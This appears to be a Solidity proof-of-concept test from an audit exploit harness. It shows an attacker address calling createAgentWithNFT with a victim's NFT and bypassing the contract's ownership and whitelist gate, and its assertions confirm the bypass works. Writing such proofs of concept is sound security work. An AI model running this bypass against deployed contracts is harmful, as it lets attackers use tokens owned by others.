// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_201_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        MockERC721 nft = new MockERC721();
        address victim = address(0xBEEF);
        address attacker = address(0xBAD);
        uint256 tokenId = 1;

        nft.mint(victim, tokenId);
        blueprint.setNFTContractAddress(address(nft));

        bytes32 pid = keccak256("project-l04");
        string memory proposal = "base64Proposal";
        string memory serverURL = "https://example.com";
        address privateWorker = address(0);

        bytes memory data = abi.encodeWithSelector(
            blueprint.createAgentWithNFT.selector,
            pid,
            proposal,
            privateWorker,
            serverURL,
            tokenId
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed: ownership gate enforced");

        bytes32 req = blueprint.getLatestDeploymentRequestID(attacker);
        assertTrue(req != bytes32(0), "agent not created");
    }
}
